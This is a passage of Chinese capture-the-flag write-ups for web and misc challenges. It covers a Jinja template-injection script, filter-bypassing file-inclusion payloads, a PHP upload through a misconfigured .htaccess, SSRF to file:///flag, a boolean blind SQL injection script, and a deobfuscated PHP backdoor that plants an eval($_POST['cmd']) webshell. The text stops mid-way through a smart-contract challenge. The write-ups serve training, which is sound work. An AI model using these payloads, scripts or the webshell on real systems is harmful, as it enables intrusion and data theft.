            payload_parts.append("{{lipsum.__globals__['__builtins__']['__import__']('statistics').mean([1,2,3])}}")

        elif func == 'choice':

            payload_parts.append("{{lipsum.__globals__['__builtins__']['__import__']('random').choice(['a','b'])}}")

   

    payload = ''.join(payload_parts)

   

    # 提交payload

    resp = requests.post(url, data={'submit': payload})

   

    # 提取flag

    if 'flag' in resp.text:

        try:

            data = resp.json()

            return data.get('flag')

        except:

            match = re.search(r'flag\{[^}]+\}', resp.text)

            if match:

                return match.group(0)

   

    return None



if __name__ == "__main__":

    flag = exploit()

    if flag:

        print(f"获取到flag: {flag}")

    else:

        print("获取flag失败")

```



### 5. 获取Flag

```

flag{520ddc1d-7e34-45c7-9b96-9d39a5abafb3}

```



---



# [Web] ez-chain



## 题目信息

- **题目名称**: ez-chain

- **URL**: https://eci-2zegxn80jvtgewqlasnu.cloudeci1.ichunqiu.com/



## 解题步骤



### 1. 网站分析

**页面功能**:

- 简单的文件包含功能，通过`file`参数读取文件内容

- 包含输入过滤和输出过滤双重WAF防护



**输入点**:

- GET参数 `file` 存在文件包含漏洞



### 2. 漏洞挖掘

**测试Payload**:

```

测试1: ?file=index.php  // 测试基本功能

测试2: ?file=php://filter/convert.base64-encode/resource=index.php  // 测试PHP包装器

测试3: ?file=/etc/passwd  // 测试系统文件读取

```



**漏洞确认**:

- 存在文件包含漏洞，支持PHP包装器

- 但存在严格的输入输出过滤



**绕过思路**

1. **绕过输入过滤**：使用URL编码绕过关键词检测

   - 过滤列表：`/`, `:`, `php`, `base64`, `data`, `zip`, `rar`, `filter`, `flag`

   - 使用双重URL编码绕过



2. **绕过输出过滤**：使用ROT13编码避免包含字母`f`

   - 输出不能包含字母`f`，且会自动base64解码

   - ROT13编码将`f`转换为`s`，完美绕过



3. **构造payload**：读取`/flag`文件




### 3. 漏洞利用

### 第一步：绕过输入过滤



我们需要读取 `/flag` 文件，但直接使用 `file=/flag` 会被拦截：

- `/` 在过滤列表中

- `flag` 在过滤列表中



**解决方案**：使用 PHP 包装器 + URL 编码



原始 payload：

```

php://filter/string.rot13/resource=/flag

```



编码规则：

- `php` → `p%68p`（编码中间的 `h`）

- `:` → `%3a`

- `/` → `%2f`

- `filter` → `f%69lter`（编码中间的 `i`）

- `flag` → `fl%61g`（编码中间的 `a`）



得到中间形式：

```

p%68p%3a%2f%2ff%69lter%2fstring.rot13%2fresource=%2ffl%61g

```



### 第二步：防止自动 URL 解码



PHP 会对 GET 参数自动进行一次 URL 解码，所以需要把 `%` 再次编码为 `%25`：



最终 payload：

```

p%2568p%253a%252f%252ff%2569lter%252fstring.rot13%252fresource=%252ffl%2561g

```



### 第三步：绕过输出过滤



由于 flag 内容包含 `flag{...}`，直接输出会被拦截。使用 `string.rot13` 过滤器：



- ROT13 会把所有字母旋转 13 位

- `f` → `s`，`l` → `y`，`a` → `n`，`g` → `t`

- 这样输出内容就不含字母 `f` 了



## 完整攻击过程



### 1. 构造最终 URL

```

https://eci-2zegxn80jvtgewqlasnu.cloudeci1.ichunqiu.com/?file=p%2568p%253a%252f%252ff%2569lter%252fstring.rot13%252fresource=%252ffl%2561g

```



### 2. 服务器处理过程

1. PHP 收到 `file=p%2568p%253a...` 参数

2. 自动 URL 解码一次：`p%68p%3a%2f%2ff%69lter%2fstring.rot13%2fresource=%2ffl%61g`

3. `filter()` 检查：字符串中没有 `/`, `:`, `php` 等字面值，通过检查

4. `urldecode($file)` 再次解码：`php://filter/string.rot13/resource=/flag`

5. `file_get_contents()` 执行：

   - 读取 `/flag` 文件内容

   - 应用 `string.rot13` 过滤器进行编码

6. `filter_output()` 检查：ROT13 编码后的内容不含 `f`，通过检查

7. 返回编码后的内容



### 3. 获取到的响应

```

synt{988p246o-890p-4n0o-9s02-94108oqonoo3}

```



### 4. ROT13 解码



最终 flag：

```

flag{988c246b-890c-4a0b-9f02-94108bdbabb3}

```

---



# [Web] mirror_gate



## 题目信息

- **题目名称**: mirror_gate

- **URL**: https://eci-2zeiq1qx3sg1x4c9z5ty.cloudeci1.ichunqiu.com/



## 解题步骤



#### 1.1 分析首页源代码

访问目标网站，查看页面源代码发现关键线索：



```html

<!-- flag is in flag.php -->

<!-- HINT: c29tZXRoaW5nX2lzX2luXy91cGxvYWRzLw== -->

```



**解码提示**：

```bash

echo "c29tZXRoaW5nX2lzX2luXy91cGxvYWRzLw==" | base64 -d

# 输出: something_is_in_/uploads/

```



这明确提示我们关注 `/uploads/` 目录。



#### 1.2 分析上传表单

找到上传处理端点：

```html

<form action="upload.php" method="post" enctype="multipart/form-data" class="upload-form">

```



#### 1.3 检查上传结果页面

访问 `upload.php`，在页面底部发现：

```html

<!--dirsearch-->

```

这提示我们可以使用目录扫描工具。



**输入点**:

- 文件上传表单 (`upload.php`)

- 上传文件内容可控



#### 2.1 扫描上传目录

使用 hackber 扫描上传目录：

```bash

https://eci-2zeiq1qx3sg1x4c9z5ty.cloudeci1.ichunqiu.com/uploads/

```



#### 2.2 发现关键配置文件

扫描发现：

```

https://eci-2zeiq1qx3sg1x4c9z5ty.cloudeci1.ichunqiu.com/uploads/.htaccess

```



访问该文件内容：

```

AddType application/x-httpd-php .webp

```



#### 3.1 .htaccess 配置分析

```apache

AddType application/x-httpd-php .webp

```



**配置含义**：

- `AddType`：Apache 指令，用于添加 MIME 类型映射

- `application/x-httpd-php`：PHP 解释器的 MIME 类型

- `.webp`：WebP 图片格式文件扩展名



#### 3.2 漏洞利用条件

1. 服务器允许上传 `.webp` 文件（在白名单内）

2. `.htaccess` 配置错误，将 `.webp` 当作 PHP 执行

3. 上传目录有执行 PHP 的权限



### 第四步：绕过安全检测

參考`https://blog.csdn.net/HUANGXIN9898/article/details/145157300`

#### 4.1 初始尝试失败

最初尝试上传包含完整 PHP 标签的 WebP 文件：

```php

<?php system("cat /flag.php"); ?>

```

但服务器返回"文件内容存在安全风险"。



#### 4.2 发现过滤规则

经过测试发现：



1. **完整 PHP 标签被过滤**：`<?php ... ?>` 被检测到

2. **短标签可用**：`<? ... ?>` 可以绕过检测

3. **反引号执行命令**：`` `command` `` 可以执行系统命令

4. **include 函数可用**：`include "/flag.php"` 可以包含文件




### 第五步：实施攻击



#### 5.1 创建恶意 WebP 文件

```bash

echo '<? include "/flag.php"; ?>' > exploit.webp

```



#### 5.2 上传文件

通过网页表单上传 `exploit.webp`，服务器返回：

```

恭喜！文件上传成功。

文件: exploit.webp

文件已通过安全扫描，可放心使用。

```



#### 5.3 执行恶意代码

访问上传的文件成功显示 flag：

```

flag{58f47354-e0e8-4448-a54c-bccc7c9dd116}

```

---



# [Web] MyGo!!!



## 题目信息

- **题目名称**: MyGo!!!

- **URL**: https://eci-2zecenrwk2mdd38nbm3d.cloudeci1.ichunqiu.com/



## 解题步骤



### 1. 网站分析

**页面功能**:

- 音乐播放页面，通过代理播放音频文件

- 提供多个音乐按钮，点击后通过proxy参数获取音频

- 包含一个指向flag的按钮



**输入点**:

- GET参数 `proxy` - 存在SSRF漏洞

- flag.php页面的 `soyorin` 参数 - 存在文件读取漏洞



### 2. 漏洞挖掘

**测试Payload**:

首先尝试直接读取常见flag位置：



```python

# 测试1: 直接读取flag

/index.php?proxy=http://localhost/flag # 404

/index.php?proxy=http://localhost/flag.txt # 404

/index.php?proxy=http://127.0.0.1/flag # 404

index.php?proxy=http://localhost/flag.php  # 发现flag.php存在

/index.php?proxy=http://localhost/../../../../flag # 404

/index.php?proxy=http://127.0.0.1/../../../../flag # 404

```



获取到`flag.php`的源代码：



```php

<?php

$client_ip = $_SERVER['REMOTE_ADDR'];



// 只允许本地访问

if ($client_ip !== '127.0.0.1' && $client_ip !== '::1') {

    header('HTTP/1.1 403 Forbidden');

    echo "你是外地人，我只要\"本地\"人";

    exit;

}



highlight_file(__FILE__);

if (isset($_GET['soyorin'])) {

    $url = $_GET['soyorin'];



    echo "flag在根目录";

    // 普通请求

    $ch = curl_init($url);

    curl_setopt($ch, CURLOPT_RETURNTRANSFER, false); // 直接输出给浏览器

    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);

    curl_setopt($ch, CURLOPT_BUFFERSIZE, 8192);

    curl_exec($ch);

    curl_close($ch);

    exit;

}

?>

```



### 3. 分析漏洞点

1. **IP限制**：

   ```php

   if ($client_ip !== '127.0.0.1' && $client_ip !== '::1') {

       echo "你是外地人，我只要\"本地\"人";

       exit;

   }

   ```

   - 只允许本地IP（127.0.0.1和::1）访问



2. **存在SSRF参数**：

   ```php

   if (isset($_GET['soyorin'])) {

       $url = $_GET['soyorin'];

       // cURL请求...

   }

   ```

   - 参数名：`soyorin`

   - 可以发起任意cURL请求



3. **cURL配置**：

   ```php

   curl_setopt($ch, CURLOPT_RETURNTRANSFER, false); // 直接输出

   curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);  // 跟随重定向

   ```

   - 结果直接输出到浏览器



4. **重要提示**：

   ```php

   echo "flag在根目录";

   ```

   - 明确提示flag在根目录`/`



### 4. 漏洞利用



构造Payload：



```

https://eci-2zecenrwk2mdd38nbm3d.cloudeci1.ichunqiu.com/index.php?proxy=http://127.0.0.1/flag.php?soyorin=file:///flag

```



**URL解码分析**：

- 外层：`index.php?proxy=http://127.0.0.1/flag.php?soyorin=file:///flag`

- 内层：`flag.php?soyorin=file:///flag`



成功获取flag：

```

flag{d0f60e02-374f-4726-800a-4feda226e8e6}

```

---



# [Web] 小E的秘密计划



## 题目信息

- **题目名称**: 小E的秘密计划

- **URL**: https://eci-2zehy0lhdsve9a8x4ncc.cloudeci1.ichunqiu.com



## 解题步骤



### 1. 网站分析

访问题目提供的容器地址，获得关键信息点：

- 提示1: "定期做备份，并保存在根目录"

- 提示2: "使用git进行版本控制"  

- 提示3: "MAC助力提升开发效率"

- 提示4: "tips：先找到网站备份文件"



#### 2. 备份文件枚举

根据提示，尝试常见备份文件名：

```bash

# 尝试各种备份文件命名

/backup.zip → 404 Not Found

/www.zip → 成功下载

/web.zip → 404  

/backup.tar.gz → 404

```



**成功找到备份文件**: `https://eci-2zehy0lhdsve9a8x4ncc.cloudeci1.ichunqiu.com/www.zip`



### 3. 漏洞利用

#### 步骤1: 获取备份文件

```bash

wget https://target.com/www.zip

unzip www.zip

```



解压 `www.zip` 后得到目录结构：

```

www/

├── css/

├── public-555edc76-9621-4997-86b9-01483a50293e/

│   ├── index.html

│   ├── login.php

│   └── .git/        

└── index.html

```



发现关键目录：`public-555edc76-9621-4997-86b9-01483a50293e`（UUID格式命名）



#### 步骤2: 分析Git历史

```bash

cd public-555edc76-9621-4997-86b9-01483a50293e

git log --oneline



# 输出：

# 5fef682 (HEAD -> master) 删除提示

# 5f8ecc0 新增提示  

# 1389b47 初始化

```



查看初始化提交的详细内容：

```bash

git show 1389b47

```

返回 `login.php` 文件：

```php

<?php

require_once 'user.php';

$userData = getUserData();

if ($_SERVER['REQUEST_METHOD'] === 'POST') {

    $username = $_POST['username'] ?? '';

    $password = $_POST['password'] ?? '';



    if ($username === $userData['username'] && $password === $userData['password']) {

        header('Location: /secret-xxxxxxxxxxxxxxxxxxx');

        exit();

    } else {

        echo '登录失败,在git里找找吧';

        exit();

    }

}

```



#### 步骤3: 恢复被删除的user.php

```bash

# 搜索所有Git对象中的UUID格式密码

find .git/objects -type f | while read obj; do

    git show $(basename $(dirname $obj))$(basename $obj) 2>/dev/null | \

    grep -E "[a-f0-9]{8}-[a-f0-9]{4}-4[a-f0-9]{3}-[89aAbB][a-f0-9]{3}-[a-f0-9]{12}" && \

    echo "Found in: $obj"

done



# 输出：

#+        'password' => 'f75cc3eb-21e0-4713-9c30-998a8edb13de'

#Found in: .git/objects/35/3b98f7c2fe77a5a426bf73576f5113820c4669

#        'password' => 'f75cc3eb-21e0-4713-9c30-998a8edb13de'

#Found in: .git/objects/f3/d34d7cb96b5bcdcda980a1413d2e35154e98de



```



检查Git引用记录：

```bash

git reflog

# 输出显示存在test分支的提交记录

git checkout 353b98f  # 切换到test分支的提交

```



成功恢复 `user.php` 文件：

```php

<?php

function getUserData() {

    return [

        'username' => 'admin',

        'password' => 'f75cc3eb-21e0-4713-9c30-998a8edb13de'

    ];

}

```



**获得登录凭证**：

- 用户名: `admin`

- 密码: `f75cc3eb-21e0-4713-9c30-998a8edb13de`




#### 步骤4: 登录系统

使用凭证登录：

- 用户名: `admin`

- 密码: `f75cc3eb-21e0-4713-9c30-998a8edb13de`



登录成功后重定向到：

```

https://eci-2zehy0lhdsve9a8x4ncc.cloudeci1.ichunqiu.com/secret-1c84a90c-d114-4acd-b799-1bc5a2b7be50/

```

控制面板页面显示提示：

> "恭喜你，离flag只差一步了。提示：小E拿mac写的这段代码。这会泄露什么吗？"



**关键线索**: Mac系统开发会自动生成 `.DS_Store` 文件




#### 步骤5: 发现隐藏文件

访问secret目录的`.DS_Store`文件，解析后发现隐藏文件：



(使用工具如`forBy` 參考: `https://cn-sec.com/archives/3927345.html`）

```

/secret-1c84a90c-d114-4acd-b799-1bc5a2b7be50/ffffllllaaaagggg114514

```



#### 3. 获取Flag

直接访问发现的flag文件：

```

https://eci-2zehy0lhdsve9a8x4ncc.cloudeci1.ichunqiu.com/secret-1c84a90c-d114-4acd-b799-1bc5a2b7be50/ffffllllaaaagggg114514

```



**获得最终Flag**:

```

flag{257de3ec-df10-43ac-a0b1-2532915363aa}

```

---



# [Web] 白帽小K的故事(2)



## 题目信息

- **题目名称**: 白帽小K的故事(2)

- **URL**: https://eci-2zeg4m5lpz5r43zjjkt5.cloudeci1.ichunqiu.com



## 解题步骤



### 1. 网站分析

**页面功能**:

- 信息查询系统

- 通过POST请求 `/search` 接口查询数据库

- 返回简单的存在/不存在状态



**关键信息从Hint对话中获取**：

- 后端SQL查询语句：`SELECT 1 from Terra.animal WHERE name = '$name'`

- 提示使用"盲注"技术



**输入点**:

- 测试发现`name`参数存在SQL注入，但存在过滤：

- 单引号 `'` 会导致500错误

- `--+`,`+`会被检测并返回"Invalid characters detected"



### 2. 漏洞挖掘

经过多次测试，发现可以使用以下技术绕过过滤：



參考`https://newstar.wiki/wp/2024/week3/web/blindsql1.html`



- 如空格被过滤，可以使用括号绕过

- 如等号被过滤，可以使用LIKE绕过

- 条件为真 → 返回 `{"status":"ok","message":"Found"}`

- 条件为假 → 返回 `{"status":"error","message":"Not Found"}`



### 3. 漏洞利用

**利用思路**:

1. 使用括号代替空格绕过过滤

2. 利用布尔盲注逐字符提取数据

3. 使用二分搜索算法提高效率



### 4. 数据库信息收集



#### 4.1 获取当前数据库

```python

payload = "amiya'and(database()like'Terra')and'1'='1"

```

发现当前数据库为`Terra`



#### 4.2 获取所有数据库

```python

import requests



url = "https://eci-2zeg4m5lpz5r43zjjkt5.cloudeci1.ichunqiu.com:80/search"



def check(payload):

    data = {"name": payload}

    try:

        r = requests.post(url, data=data)

        return r.json().get("status") == "ok"

    except:

        return False



def get_length(query):

    for length in range(1, 1000):

        payload = f"amiya'and(length({query})={length})and'1'='1"

        if check(payload):

            return length

    return 0



def get_char(query, position):

    low, high = 32, 126

    while low <= high:

        mid = (low + high) // 2

        payload = f"amiya'and(ascii(substr({query},{position},1))>{mid})and'1'='1"

        if check(payload):

            low = mid + 1

        else:

            payload = f"amiya'and(ascii(substr({query},{position},1))={mid})and'1'='1"

            if check(payload):

                return chr(mid)

            high = mid - 1

    return None



# 查询所有数据库

dbs_query = "(select(group_concat(schema_name))from(information_schema.schemata))"

length = get_length(dbs_query)

print(f"数据库名总长度: {length}")



if length > 0:

    dbs = ""

    for i in range(1, length + 1):

        char = get_char(dbs_query, i)

        if char:

            dbs += char

            print(f"进度: {i}/{length}, 数据库: {dbs}")

        else:

            break

   

    print(f"所有数据库: {dbs}")

```

发现存在多个数据库：`mysql,information_schema,performance_schema,sys,Terra,Flag`



**关键发现**：存在`Flag`数据库！



#### 4.3 获取Flag数据库的表

```python

import requests



url = "https://eci-2zeg4m5lpz5r43zjjkt5.cloudeci1.ichunqiu.com:80/search"



def check(payload):

    data = {"name": payload}

    try:

        r = requests.post(url, data=data)

        return r.json().get("status") == "ok"

    except:

        return False



def get_length(query):

    for length in range(1, 1000):

        payload = f"amiya'and(length({query})={length})and'1'='1"

        if check(payload):

            return length

    return 0



def get_char(query, position):

    low, high = 32, 126

    while low <= high:

        mid = (low + high) // 2

        payload = f"amiya'and(ascii(substr({query},{position},1))>{mid})and'1'='1"

        if check(payload):

            low = mid + 1

        else:

            payload = f"amiya'and(ascii(substr({query},{position},1))={mid})and'1'='1"

            if check(payload):

                return chr(mid)

            high = mid - 1

    return None



# 查询Flag数据库的所有表

flag_tables_query = "(select(group_concat(table_name))from(information_schema.tables)where(table_schema='Flag'))"

length = get_length(flag_tables_query)

print(f"表名总长度: {length}")



if length > 0:

    tables = ""

    for i in range(1, length + 1):

        char = get_char(flag_tables_query, i)

        if char:

            tables += char

            print(f"进度: {i}/{length}, 表名: {tables}")

        else:

            break

   

    print(f"Flag数据库的表: {tables}")

```

发现Flag数据库中有`flag`表



### 5. 获取Flag数据



#### 5.1 盲注脚本



使用二分搜索算法提高盲注效率：



```python

import requests

import time



url = "https://eci-2zeg4m5lpz5r43zjjkt5.cloudeci1.ichunqiu.com:80/search"



def check(payload):

    data = {"name": payload}

    try:

        r = requests.post(url, data=data)

        return r.json().get("status") == "ok"

    except:

        return False



def get_length(query):

    for length in range(1, 1000):

        payload = f"amiya'and(length({query})={length})and'1'='1"

        if check(payload):

            return length

    return 0



def get_char(query, position):

    low, high = 32, 126

    while low <= high:

        mid = (low + high) // 2

        payload = f"amiya'and(ascii(substr({query},{position},1))>{mid})and'1'='1"

        if check(payload):

            low = mid + 1

        else:

            payload = f"amiya'and(ascii(substr({query},{position},1))={mid})and'1'='1"

            if check(payload):

                return chr(mid)

            high = mid - 1

    return None



def blind_injection():

    flag_query = "(select(flag)from(Flag.flag))"

    flag_length = get_length(flag_query)

    print(f"flag数据长度: {flag_length}")

   

    if flag_length == 0:

        print("未找到flag数据")

        return

   

    flag_data = ""

    for i in range(1, flag_length + 1):

        char = get_char(flag_query, i)

        if char:

            flag_data += char

            print(f"进度: {i}/{flag_length}, Flag: {flag_data}")

            time.sleep(0.1)

        else:

            break

   

    print(f"最终Flag: {flag_data}")



if __name__ == "__main__":

    blind_injection()

```



### 5. 最终结果



成功获取到flag：

```

flag{d40572db-0165-4f86-9543-396299841124}

```

---

# Week 4


# Misc 题目



# [Misc] 混乱的网站



## 题目信息

- 题目名称：混乱的网站（Misc）

- Flag 格式：`flag{flag1_flag2}`



## 解题思路与步骤



### 1. 前端代码梳理（function.js）

- 首页 `index.php` 的 Misc 卡片内有隐藏按钮，点击会触发 `_return()`。

- `function.js` 经过简单混淆，核心为：

    - 两个数组：`Aij$cmYht1`（Base64 的 URL 列表）与 `lot2`（Base64 的提示词列表）。

    - 下标选择函数 `_pick(arr, idx)`，实际调用为 `_pick(arr, 2)`，以及 `_b64decode`。

    - 解码 `lot2` 后得到提示集合：

        - `fack_flag_`、`flag_fack_`、`js_very_good`、`js_fcuk`、`how_about_js`

    - lot2 的原始內容其實是每個字元以 `\xNN` 混淆的 base64 字串，直接還原即可：

        ```python

        import base64



        # 混淆後的 lot2 原始內容

        lot2 = [

            '\x5a\x6d\x46\x6a\x61\x31\x39\x6d\x62\x47\x46\x6e\x58\x77\x3d\x3d',

            '\x5a\x6d\x78\x68\x5a\x31\x39\x6d\x59\x57\x4e\x72\x58\x77\x3d\x3d',

            '\x61\x6e\x4e\x66\x64\x6d\x56\x79\x65\x56\x39\x6e\x62\x32\x39\x6b',

            '\x61\x6e\x4e\x66\x5a\x6d\x4e\x31\x61\x77\x3d\x3d',

            '\x61\x47\x39\x33\x58\x32\x46\x69\x62\x33\x56\x30\x58\x32\x70\x7a'

        ]



        # 直接 print(lot2) 就會自動還原成 base64 字串

        b64_list = [s for s in lot2]

        print('base64 字串:', b64_list)



        # base64 解碼得到 flag1 候選

        decoded = [base64.b64decode(s).decode() for s in b64_list]

        print('flag1 候選:', decoded)

        ```

        輸出：

        ```

        base64 字串: ['ZmFja19mbGFnXw==', 'ZmxhZ19mYWNrXw==', 'anNfdmVyeV9nb29k', 'anNfZmN1aw==', 'aG93X2Fib3V0X2pz']

        flag1 候選: ['fack_flag_', 'flag_fack_', 'js_very_good', 'js_fcuk', 'how_about_js']

        ```



### 2. 后端隐藏代码（dashboard.php）

- 通过目录扫描发现可下载 `www.zip`，解压后获得 `www/dashboard.php`，其中存在一段被加密的php代码 `eval(gzinflate(base64_decode('...')));` 。

- 解码流程：

1. 外层解码（base64 + gzinflate）

    ```php

    eval(gzinflate(base64_decode('hVNdb+I4FH1faf/DqlpL7cvIMSQhqrorAnFCaAI4sRP8li8VsBMYYJqSUf/7GqadMtqtVorkI59zz7nXjn//7c8ZhLMZfPi2l2VVbMvq9gYYjgbMITAQQBgYY2BoOtBHwDSA2YfAsNAAoDEwITAHwNSBqdQWQEMDGEqEgGEDow8Mtaerch0YA2D0gKk+Exi4D5DijZ7Cw5u7+0s+nD289fG99/rlHRofsHe13YOv5yoF4cN/8Rr8wKj/6b7yUCY/PM5e369obXAVd4FXigvU/u0Fr/oxr7x6r+9DfvnJI3QVcDUnsq6w8cvMH/i6Vv9Uf189Z/L2Lfn2xncGbdwN22AM13HPznKEm6KRy1jsxhHGBq91myGyLygLs1pDtGYac/1DieSICflIvFVH3RASKWOisSBzsVfUVl2wlVwiOc+9chE7WFRSulmt+xQSypLjMXL8holjWlF9WyA/ihqOExG2FcZanBK03MhH3pRGkfgLAstTsGGMMDJbUL7JGMdsI2GBFzqn/FCObcwdPSmgP82SF6F4d9GJlkvxwurgREXZJGzZqhyDIPwYeOGcpr7HNawVKe9XNQlZJ9MCy13i+WTGGGYdu+Rz911PYDH2p2/6fuXJ54veXfWYZG7lSLGkh7aAmsyRvs3do8M7f8/q1Trw8JY4h2fCMIzQijBJOhrjr1m6UqdhjWdpuY/rYxN3/ilqbE4SNg9i2yvFpFX5ayJITNwtLBxfCxp/VFHSJlQGGfW10JVB3CMtwcOukHhLZchLetwxHIoChVnV+JuiIU3uERzDQKfO5CVLGVfn5nBNLrgb9rNNaS82T/vMIWq+MM01tqZO0XGJk6jx1bxWXOFlbynt5xhxXni4y52Qcimj8/nGG1IvkWhV3y9Z41MmdqfK3XmZV57v4yUT1olhPi1EX4+guj+I22AjJ0TiWeTwHkXWz/uIhEVKj7SB2E1iDe9Y6pOSlquos7vcDdqzH9tgHEg/KerQyNV/WIljnLvbt/6eulisGsr4hNcMLpKgLYQ1iqhuLxH7GiL1P3VyTd3Bc9k41jyamDzlq3z01My7fvO4JvNgbM8DZ7C9vA04aIPRkziv53cyHZEzp97L8OCrcrUqfnuaRu3/aH7wZ/yZ9leN2E3jw8PN3d39H3//9Q8=')));

    ```

    ```bash

    php -r '$s = "外层_base64字符串"; echo gzinflate(base64_decode($s));' > decoded_outer.php

    ```

   得到中间 PHP（含 $O0O000 池 / 索引拼接 / 内层 base64）。

   ```

    $O00OO0=urldecode("%6E1%7A%62%2F%6D%615%5C%76%740%6928%2D%70%78%75%71%79%2A6%6C%72%6B%64%679%5F%65%68%63%73%77%6F4%2B%6637%6A");$O00O0O=$O00OO0{3}.$O00OO0{6}.$O00OO0{33}.$O00OO0{30};$O0OO00=$O00OO0{33}.$O00OO0{10}.$O00OO0{24}.$O00OO0{10}.$O00OO0{24};$OO0O00=$O0OO00{0}.$O00OO0{18}.$O00OO0{3}.$O0OO00{0}.$O0OO00{1}.$O00OO0{24};$OO0000=$O00OO0{7}.$O00OO0{13};$O00O0O.=$O00OO0{22}.$O00OO0{36}.$O00OO0{29}.$O00OO0{26}.$O00OO0{30}.$O00OO0{32}.$O00OO0{35}.$O00OO0{26}.$O00OO0{30};eval($O00O0O("JE8wTzAwMD0iT3Bab2FncnlYTkpDSFF6Zm5BV2RrcUVNam12UmV1VGJsd2lCVklLRHhzUGN0RllTR1VMaGFHcm9mcVhlY2lPbHdQTEFkellGam5JU0RUVWttSEJnVktXeU5oc2JSSnZFWkNweFF1TXR2YjlLZnd6cWJQR0dyMjVVRVROQUZjaVZFVjl0cFQ5ZUZsdDBFZE5Wc0JKaWxkaVZGQzkwZlkxVmMyUkdnWVYwc2J6R2FLMHNPUXJHZ1F1cXZ4emRNVzlXcFlpWHJROVVFVzVLZnd6ZGFLMHNPUXR0cDJKcXZ4emR4eHlvcFlpWGh3VlVGeElkYUswc01lb25obGtEZzJrVmhiMHFoREsvRVF0S2hRVlRzUTFqaXh0RU9DOXdrTmtnTzJySnBZRWVPMTBHdkIwZGFiRkRTRGo0cEJ1MnJCeURwWUlMaUJ1NGlMT3RwRFAzclFoUlNZdUtpVFNkc2NaenJjcnRnbHRFT0M5UEIxaXVZZUZEZ1lQZGN4ajdBQjgraERKcXNXb1ViUEczZlFWSnJ4em9TeFY3YlBvT2ZZcHFzbENUZllSVmMyTjRmY2kwRWVxanJUVkpyeGpHaHdKaWxxak9yVFZKck45S0Zja0FwMjlIRlFOSEZ3U29PUXJHZ1F1Sk9RdHRwMkpIT1FpVXJRdUdhSzBzbGMwaWxxVjFFMlJWcmN6b2lCektTbGo3YlBvT2gzTkhnUVZIZmV0QWMwck9CSU5BY2VqN2JQRzliUG8vdnE9PSI7ZXZhbCgnPz4nLiRPMDBPME8oJE8wT08wMCgkT08wTzAwKCRPME8wMDAsJE9PMDAwMCoyKSwkT08wTzAwKCRPME8wMDAsJE9PMDAwMCwkT08wMDAwKSwkT08wTzAwKCRPME8wMDAsMCwkT08wMDAwKSkpKTs=")); ?>

    ```



2. 提取内层 base64 并解码



    中间代码常包含一个长的 base64 字符串（被赋给 $O0O000）。把它提取并解码：

    ```bash

    grep -oP '"[A-Za-z0-9+/=]{40,}"' decoded_outer.php | head -n1 | tr -d '"' > temp.b64

    php -r 'echo base64_decode(trim(file_get_contents("temp.b64")));' > inner_decoded.php

    ```

    ```

    $O0O000="OpZoagryXNJCHQzfnAWdkqEMjmvReuTblwiBVIKDxsPctFYSGULhaGrofqXeciOlwPLAdzYFjnISDTUkmHBgVKWyNhsbRJvEZCpxQuMtvb9KfwzqbPGGr25UETNAFciVEV9tpT9eFlt0EdNVsBJildiVFC90fY1Vc2RGgYV0sbzGaK0sOQrGgQuqvxzdMW9WpYiXrQ9UEW5KfwzdaK0sOQttp2JqvxzdxxyopYiXhwVUFxIdaK0sMeonhlkDg2kVhb0qhDK/EQtKhQVTsQ1jixtEOC9wkNkgO2rJpYEeO10GvB0dabFDSDj4pBu2rByDpYILiBu4iLOtpDP3rQhRSYuKiTSdscZzrcrtgltEOC9PB1iuYeFDgYPdcxj7AB8+hDJqsWoUbPG3fQVJrxzoSxV7bPoOfYpqslCTfYRVc2N4fci0EeqjrTVJrxjGhwJilqjOrTVJrN9KFckAp29HFQNHFwSoOQrGgQuJOQttp2JHOQiUrQuGaK0slc0ilqV1E2RVrczoiBzKSlj7bPoOh3NHgQVHfetAc0rOBINAcej7bPG9bPo/vq==";eval('?>'.$O00O0O($O0OO00($OO0O00($O0O000,$OO0000*2),$OO0O00($O0O000,$OO0000,$OO0000),$OO0O00($O0O000,0,$OO0000))));

    ```

3. 模拟 substr/strtr 拼接逻辑并获取最终 PHP



    ```bin

    python3 - <<'PY'

    import re,base64

    s = open('inner_decoded.php','r',encoding='utf-8',errors='replace').read()

    pool = re.search(r'\$O0O000\s*=\s*"(.*?)";', s, re.S).group(1)

    # 题中 OO0000 = 52（可从 decoded_outer.php 的 $OO0000 定义解析得到）

    n = 52

    a = pool[n*2:]

    b = pool[n:n*2]

    c = pool[0:n]

    minlen = min(len(b), len(c))

    a_trans = a.translate(str.maketrans(b[:minlen], c[:minlen]))

    out = base64.b64decode(a_trans).decode('utf-8',errors='replace')

    print(out)

    open('recovered_final.php','w',encoding='utf-8').write(out)

    PY

    ```



    ```php

    <?php

    ignore_user_abort(true);

    set_time_limit(0);

    $file = './backdoor.php';

    $hack = 'I hack you!';

    /** $code = "<?php if(md5(\$_GET['flag2'])=='87c298a56e0caa355872ab47db11e06c'){@eval(\$_POST['cmd']);}?>"; **/

    while (1){

            if (!file_exists($file)) {

                    file_put_contents($file,$hack.$code);

            }

            usleep(5000);

            #unlink(__FILE__);

    }

    ?>

    ```

- 得到一段 PHP 代码，核心片段如下：

    ```php

    /** $code = "<?php if(md5($_GET['flag2'])=='87c298a56e0caa355872ab47db11e06c'){...}?>"; **/

    ```

    这说明 dashboard.php 会校验 `md5(flag2)` 是否等于 `87c298a56e0caa355872ab47db11e06c`。



    反查 MD5 原文

    - 使用在线平台（如 cmd5.com）查询该 MD5：

        - `87c298a56e0caa355872ab47db11e06c` → 明文 `ns2025`




### 4. 组合最终 Flag

- flag1：`js_very_good`

- flag2：`ns2025`



最终答案：

```

flag{js_very_good_ns2025}

```

---



# [Misc] SimpleVault 智能合约

## 题目信息

- **题目名称**: SimpleVault 智能合约

- **合约地址**: 0x88DC8f1de5Ff74d644C1a1defDc54869E5Ce3c08  

- **区块链网络**: Sepolia 测试链



## 解题步骤



### 1. 合约分析

**合约功能**:

```solidity

contract SimpleVault {

    string private flag = "flag{fake_flag}";

    uint256 private password = 0x0721;

    mapping(address => bool) public unlocked;

   

    function unlock(uint256 _password) external {

        require(!unlocked[msg.sender], "Already unlocked!");

        if (_password == password) {

            unlocked[msg.sender] = true;

        }

    }

   

    function getFlag() external view returns (string memory) {

        require(unlocked[msg.sender], "Vault is locked. Unlock it first!");

        return flag;

    }

}

```



**关键逻辑**:

- 需要调用 `unlock()` 并传入正确密码来解锁

- 解锁后调用 `getFlag()` 获取 flag

- 密码存储在私有变量 `password` 中



### 2. 漏洞挖掘

**密码分析**:

- 合约中硬编码密码 `uint256 private password = 0x0721;`

- 十六进制 `0x0721` = 十进制 `1825`



### 3. 漏洞利用

**利用思路**:

